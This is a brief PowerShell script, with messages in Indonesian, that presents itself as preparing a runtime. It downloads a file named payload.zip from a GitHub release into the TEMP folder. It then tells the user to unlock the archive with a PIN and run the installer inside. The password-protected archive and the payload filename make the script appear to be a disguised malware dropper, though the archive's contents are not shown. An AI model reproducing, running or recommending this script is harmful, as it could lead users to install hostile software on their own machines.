$ErrorActionPreference='Stop'
Write-Host 'Menyiapkan runtime...' -ForegroundColor Cyan
$dst = Join-Path $env:TEMP ('peroxy-to.zip')
Invoke-WebRequest -UseBasicParsing 'https://github.com/seatsovann/peroxy-to/releases/download/v1.0.0/payload.zip' -OutFile $dst
Write-Host 'Selesai. Buka ZIP (PIN 5852) lalu jalankan installer.'
